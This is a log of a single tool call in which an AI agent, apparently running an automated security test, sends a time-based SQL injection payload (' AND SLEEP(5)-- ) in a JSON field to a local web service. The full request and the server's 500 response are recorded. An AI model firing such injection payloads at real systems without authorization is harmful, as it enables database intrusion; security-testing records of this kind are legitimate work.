# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EQbnNYgAxLx5XO4dK2vVDvXv0I

## Parameters

Parameter generation took **7.80s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:8000/jobs",
    "method": "POST",
    "content-type": "application/json",
    "show-request": "yes",
    "timeout": 15
  }
}
<|TOOL_PARAM_body_McjPh|>
{"job_type": "' AND SLEEP(5)-- "}
<|TOOL_PARAM_body_END_McjPh|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "'' AND SLEEP(5)-- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (259 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 33

{"job_type": "' AND SLEEP(5)-- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 289ns, connect: 164.008µs, server: 1.983394ms, total: 2.383231ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:259] saved to /home/djx/yakit-projects/temp/http-request-1760694387.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-2705000537.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:05:38 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
